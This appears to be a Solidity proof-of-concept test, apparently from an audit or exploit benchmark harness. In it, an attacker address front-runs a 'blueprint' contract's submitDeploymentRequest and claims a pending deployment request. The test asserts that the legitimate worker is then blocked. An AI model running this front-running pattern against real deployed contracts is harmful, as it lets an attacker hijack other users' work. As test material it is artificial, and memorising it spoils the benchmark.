// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_446_L05_r1 is ExhibitHarness {
    function _createRequest(address user, bytes32 pid, string memory proposal)
        private
        returns (bytes32 rid)
    {
        vm.prank(user);
        rid = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, "server");
    }

    function _submitData(bytes32 pid, bytes32 rid) private pure returns (bytes memory) {
        return abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, rid);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xA77AC);
        address worker = address(0xB0B);
        address user = address(0xCAFE);

        _attacker(attacker);
        _victim(worker);
        _protocol(address(blueprint));

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 pid2 = bytes32(uint256(2));

        bytes32 rid1 = _createRequest(user, pid1, "proposal-one");
        bytes32 rid2 = _createRequest(user, pid2, "proposal-two");

        // Legitimate worker accepts the first issued request.
        vm.prank(worker);
        bool okBefore = _probe(
            "worker_submit_deployment_request",
            address(blueprint),
            _submitData(pid1, rid1)
        );
        assertTrue(okBefore, "legitimate worker submit should succeed before attack");

        // Attacker front-runs and picks up the second issued request.
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pid2, rid2);

        // A fresh legitimate worker operation on the second request must now revert.
        vm.prank(worker);
        bool okAfter = _probe(
            "worker_submit_deployment_request",
            address(blueprint),
            _submitData(pid2, rid2)
        );
        assertFalse(okAfter, "legitimate worker submit should be blocked after attacker pickup");
    }
}
